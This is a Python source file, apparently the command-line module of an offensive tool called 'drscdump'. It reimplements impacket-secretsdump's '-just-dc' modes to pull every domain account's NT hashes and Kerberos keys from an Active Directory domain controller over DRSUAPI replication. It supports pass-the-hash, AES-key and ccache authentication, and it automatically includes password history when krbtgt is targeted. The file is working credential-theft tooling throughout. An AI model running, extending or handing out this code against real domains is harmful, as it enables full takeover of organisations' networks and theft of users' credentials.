"""drscdump command line: impacket-secretsdump's just-dc family over DRSUAPI only.

The CLI deliberately mirrors ``impacket-secretsdump`` for the ``-just-dc*``
switches and reuses impacket's :class:`NTDSHashes` machinery for parsing and
printing, so hash lines and the "Kerberos keys grabbed" section stay
byte-identical.  The only thing that changes is how the RPC fabric is built:
Kerberos + endpoint mapper (TCP/135) + the dynamic DRS port; never SMB, never
LDAP.
"""

from __future__ import annotations

import argparse
import getpass
import logging
import os
import sys

from impacket import version
from impacket.examples import logger
from impacket.examples.secretsdump import NTDSHashes, _print_helper

from .errors import DrscdumpError
from .remoteops import SMBSessionShim, SMBFreeRemoteOperations, binding_port
from .target import (
    DEFAULT_RETRIES,
    DEFAULT_TIMEOUT,
    Target,
    format_epoch,
    load_ccache_tickets,
    load_password_tickets,
    resolve_dc_ip,
    split_target_string,
)

LOG = logging.getLogger('drscdump')

PROG = 'drscdump'

# -- switches that only make sense when SMB/VSS/remote-exec is available ------
_UNSUPPORTED_FLAGS = (
    ('-sam', 'sam', 'dumps local SAM (SMB)'),
    ('-security', 'security', 'dumps local LSA secrets (SMB)'),
    ('-system', 'system', 'reads the SYSTEM hive (SMB)'),
    ('-ntds', 'ntds', 'parses an NTDS.dit file (SMB/VSS)'),
    ('-use-vss', 'use_vss', 'copies NTDS.dit through VSS (SMB/exec)'),
    ('-exec', 'exec_', 'remote execution (SMB)'),
    ('-smbexec', 'smbexec', 'remote execution (SMB)'),
    ('-wmiexec', 'wmiexec', 'remote execution (SMB)'),
    ('-ldapfilter', 'ldapfilter', 'LDAP-based user selection'),
)


# impacket's NTDSHashes.SECRET_TYPE is a plain class of ints, not an Enum.
_SECRET_TYPE_NAMES = {
    value: name
    for name, value in vars(NTDSHashes.SECRET_TYPE).items()
    if not name.startswith('_') and isinstance(value, int)
}


class SecretSink:
    """``perSecretCallback`` that prints like impacket but counts what it saw."""

    def __init__(self):
        self.counts = {}
        self.total = 0

    def __call__(self, secret_type, secret):
        name = getattr(secret_type, 'name', None)
        if name is None:
            name = _SECRET_TYPE_NAMES.get(secret_type, str(secret_type))
        self.counts[name] = self.counts.get(name, 0) + 1
        self.total += 1
        _print_helper(secret)

    def count(self, name):
        return self.counts.get(name, 0)


def build_arg_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog=PROG,
        description='Dump domain credentials through DRSUAPI only (Kerberos + '
                    'RPC endpoint mapper; no SMB, no LDAP). Drop-in for '
                    'impacket-secretsdump -just-dc / -just-dc-user / '
                    '-just-dc-ntlm.')

    parser.add_argument('target', nargs='?', default='',
                        help='[[domain/]username][@dc-fqdn]')
    parser.add_argument('-dc-ip', dest='dc_ip', action='store', default=None,
                        help='IP address of the DC (the endpoint mapper target)')
    parser.add_argument('-dc-host', dest='dc_host', action='store', default=None,
                        help='FQDN of the DC; used as the Kerberos SPN host/<fqdn>')
    parser.add_argument('-domain', dest='domain', action='store', default=None,
                        help='domain FQDN or NetBIOS name (default: from target)')

    parser.add_argument('-k', action='store_true', default=False,
                        help='use the Kerberos ccache (see --ccache / $KRB5CCNAME)')
    parser.add_argument('--ccache', dest='ccache', action='store', default=None,
                        help='path to the Kerberos ccache (default: $KRB5CCNAME)')
    parser.add_argument('-no-pass', dest='no_pass', action='store_true', default=False,
                        help="don't ask for a password (Kerberos ccache only)")
    parser.add_argument('-hashes', dest='hashes', action='store', default='',
                        help='LMHASH:NTHASH, used to request the TGT via AS-REQ')
    parser.add_argument('-password', dest='password', action='store', default=None,
                        help='password used for the AS-REQ (usually prompted instead)')
    parser.add_argument('-aesKey', dest='aes_key', action='store', default='',
                        help='AES key (128 or 256 bit) used for the AS-REQ')

    parser.add_argument('-just-dc', dest='just_dc', action='store_true', default=False,
                        help='dump the whole domain through DRSUAPI')
    parser.add_argument('-just-dc-user', dest='just_dc_user', action='store',
                        default=None, metavar='NAME',
                        help='dump a single account (e.g. krbtgt, DOMAIN\\user)')
    parser.add_argument('-just-dc-ntlm', dest='just_dc_ntlm', action='store_true',
                        default=False, help='only NT hashes (skip Kerberos keys)')
    parser.add_argument('-history', dest='history', action='store_true', default=False,
                        help='include password history')
    parser.add_argument('-outputfile', dest='outputfile', action='store', default=None,
                        help='base name for the .ntds/.ntds.kerberos output files')
    parser.add_argument('-debug', dest='debug', action='store_true', default=False,
                        help='turn on debug output (bindings, SPN, ports, counts)')
    parser.add_argument('-ts', dest='ts', action='store_true', default=False,
                        help='adds timestamp to every logging output')

    parser.add_argument('-timeout', dest='timeout', type=float, default=DEFAULT_TIMEOUT,
                        help='socket timeout in seconds for 135/DRS (default: %(default)s)')
    parser.add_argument('-retries', dest='retries', type=int, default=DEFAULT_RETRIES,
                        help='connect/bind retries (default: %(default)s)')
    parser.add_argument('-no-samr', dest='no_samr', action='store_true', default=False,
                        help='never use SAMR; derive the domain SID with DRSCrackNames '
                             '(only with -just-dc-user)')

    for flag, dest, help_text in _UNSUPPORTED_FLAGS:
        if flag == '-ldapfilter':
            # secretsdump's -ldapfilter takes a value; swallow it so the
            # "unsupported" path is reached instead of an argparse arity error.
            parser.add_argument(flag, dest=dest, nargs='?', const=True,
                                default=False, help=argparse.SUPPRESS)
        else:
            parser.add_argument(flag, dest=dest, action='store_true',
                                default=False, help=argparse.SUPPRESS)
    return parser


def _fail(message: str, code: int = 1) -> int:
    LOG.error('%s', message)
    return code


def _resolve_target(args):
    """Split the target, fill FQDN/IP/'domain' holes and return (dc_fqdn, dc_ip, domain, username)."""

    parsed_domain, parsed_user, parsed_dc = split_target_string(args.target or '')
    domain = (args.domain or parsed_domain or '').strip()
    dc_fqdn = (args.dc_host or parsed_dc or '').strip()
    username = parsed_user

    if not dc_fqdn:
        raise DrscdumpError(
            'No DC FQDN available. Pass the target as "domain/username@dc-fqdn" '
            'or use -dc-host dc01.example.com. The FQDN is mandatory because the '
            'Kerberos SPN is host/<dc-fqdn>; there is no SMB/NetBIOS fallback.')
    dc_ip = args.dc_ip or resolve_dc_ip(dc_fqdn)
    if not domain:
        domain = '.'.join(dc_fqdn.split('.')[1:]) or dc_fqdn
    return dc_fqdn, dc_ip, domain, username


def _load_kerberos_material(args, dc_fqdn: str, dc_ip: str, domain: str, username: str):
    use_cache = bool(args.k or args.ccache)
    if use_cache:
        material = load_ccache_tickets(args.ccache or None, domain=domain,
                                       dc_fqdn=dc_fqdn, username=username)
        cache_path = args.ccache or os.environ.get('KRB5CCNAME', '')
        # impacket's "SAMR failed but we only need one user, KRB5CCNAME is set"
        # escape hatch keys off this variable; make --no-samr + -just-dc-user work
        # even when the operator passed --ccache without exporting the variable.
        if cache_path and cache_path.lower().startswith('file:'):
            cache_path = cache_path[5:]
        if cache_path and not os.environ.get('KRB5CCNAME'):
            os.environ['KRB5CCNAME'] = cache_path
        LOG.debug('Loaded Kerberos material from ccache %s (realm %s, principal %s, '
                  'TGT valid until %s)', cache_path, material.realm,
                  material.username, format_epoch(material.tgt_endtime))
        return material

    if not username:
        raise DrscdumpError(
            'A username is required for password/-hashes/-aesKey Kerberos '
            'authentication (use target domain/username@dc-fqdn).')
    if args.hashes and args.aes_key:
        LOG.info('Both -hashes and -aesKey given; the KDC will prefer the AES key.')

    password = args.password
    if args.no_pass:
        password = ''
    elif password is None and not args.hashes and not args.aes_key:
        if not sys.stdin.isatty():
            raise DrscdumpError(
                'No credential given: pass -k (ccache), -no-pass with -hashes, '
                '-aesKey, or a password over a terminal.')
        password = getpass.getpass('Password:')

    material = load_password_tickets(username, password or '', domain,
                                     hashes=args.hashes or '',
                                     aes_key=args.aes_key or '',
                                     kdc_host=dc_ip)
    LOG.debug('Obtained TGT via AS-REQ for %s@%s (realm %s)',
              material.username, dc_ip, material.realm)
    return material


def _mode_name(args) -> str:
    if args.just_dc_user:
        return 'single user %s' % args.just_dc_user
    if args.just_dc_ntlm:
        return 'just-dc-ntlm'
    return 'just-dc'


def main(argv=None) -> int:
    parser = build_arg_parser()
    args = parser.parse_args(argv)

    logger.init(ts=args.ts, debug=args.debug)
    print(version.BANNER)

    unsupported = [flag for flag, dest, _ in _UNSUPPORTED_FLAGS if getattr(args, dest, False)]
    if unsupported:
        LOG.error('unsupported: this tool is DRSUAPI-only; not available: %s',
                  ', '.join(unsupported))
        return 2

    if not (args.just_dc or args.just_dc_user or args.just_dc_ntlm):
        LOG.error('one of -just-dc, -just-dc-user NAME or -just-dc-ntlm is required '
                  '(drscdump only implements the just-dc family)')
        return 2
    if args.no_samr and not args.just_dc_user:
        LOG.error('--no-samr only supports -just-dc-user; a full -just-dc dump needs '
                  'SAMR to enumerate the account list')
        return 2
    if args.just_dc_ntlm and args.just_dc_user:
        LOG.debug('-just-dc-ntlm and -just-dc-user combined: dumping NT hash only for %s',
                  args.just_dc_user)

    remote_ops = None
    try:
        dc_fqdn, dc_ip, domain, username = _resolve_target(args)
        LOG.debug('Target: DC FQDN %s, DC IP %s, domain %s, username %s, mode %s',
                  dc_fqdn, dc_ip, domain, username or '<from ccache>', _mode_name(args))

        material = _load_kerberos_material(args, dc_fqdn, dc_ip, domain, username)

        target = Target(dc_fqdn=dc_fqdn, dc_ip=dc_ip, domain=material.realm,
                        username=material.username, kerberos=True,
                        ccache=args.ccache, kdc_host=dc_ip,
                        timeout=args.timeout, retries=args.retries,
                        no_samr=args.no_samr)

        shim = SMBSessionShim(target.dc_ip, target.dc_fqdn, target.username,
                              target.domain)
        remote_ops = SMBFreeRemoteOperations(
            shim, doKerberos=True, kdcHost=target.kdc_host,
            username=target.username, domain=target.domain,
            tgt=material.tgt, tgs=material.tgs,
            timeout=target.timeout, retries=target.retries,
            noSamr=target.no_samr)

        remote_ops._RemoteOperations__connectDrds()  # noqa: SLF001 - deliberate override
        LOG.debug('DRS session ready (%s, dynamic DRS port %s)', target.dc_fqdn,
                  binding_port(getattr(remote_ops, '_binding_drs', '') or ''))

        # A full dump needs the domain SID; a single user does not.
        local_domain_sid = None
        if not args.just_dc_user:
            local_domain_sid = remote_ops.getDomainSid()
            LOG.debug('Domain SID: %s', local_domain_sid)

        just_user = args.just_dc_user
        auto_history = False
        if just_user is not None and not args.history:
            basename = just_user.replace('/', '\\').rsplit('\\', 1)[-1].lower()
            if basename.startswith('krbtgt'):
                auto_history = True
                LOG.info('krbtgt requested without -history: enabling password history '
                         'so the previous krbtgt password is also dumped')

        sink = SecretSink()
        ntds = NTDSHashes(
            None, None,
            isRemote=True,
            history=bool(args.history or auto_history),
            noLMHash=True,
            remoteOps=remote_ops,
            justNTLM=args.just_dc_ntlm,
            outputFileName=args.outputfile,
            justUser=just_user,
            perSecretCallback=sink,
            localDomainSid=local_domain_sid,
        )

        LOG.info('Connecting to %s (%s) over DRSUAPI (Kerberos, no SMB/LDAP)',
                 target.dc_fqdn, target.dc_ip)
        try:
            ntds.dump()
        finally:
            try:
                remote_ops.finish()
            except Exception:  # pragma: no cover - best effort
                LOG.debug('cleanup raised', exc_info=True)
            remote_ops = None

        LOG.debug('Objects processed: %s (total callbacks %d)',
                  ', '.join('%s=%d' % item for item in sorted(sink.counts.items())) or 'none',
                  sink.total)
        if sink.count('NTDS') == 0:
            LOG.error('No NTDS records were dumped. Re-run with -debug for the '
                      'underlying error; a silent abort usually means the DRS bind, '
                      'DRSCrackNames lookup or DRSGetNCChanges request was rejected '
                      '(check the account\'s replication rights and that the ccache '
                      'TGT matches the target realm).')
            return 1
        LOG.info('Dumped %d object(s) and %d Kerberos key(s)',
                 sink.count('NTDS'), sink.count('NTDS_KERBEROS'))
        return 0
    except DrscdumpError as error:
        LOG.error('%s', error)
        return 1
    except (Exception, KeyboardInterrupt) as error:  # noqa: BLE001 - top-level guard
        if logging.getLogger().level == logging.DEBUG:
            import traceback
            traceback.print_exc()
        LOG.error('%s', error)
        return 1
    finally:
        if remote_ops is not None:
            try:
                remote_ops.finish()
            except Exception:  # pragma: no cover
                pass


if __name__ == '__main__':  # pragma: no cover
    sys.exit(main())
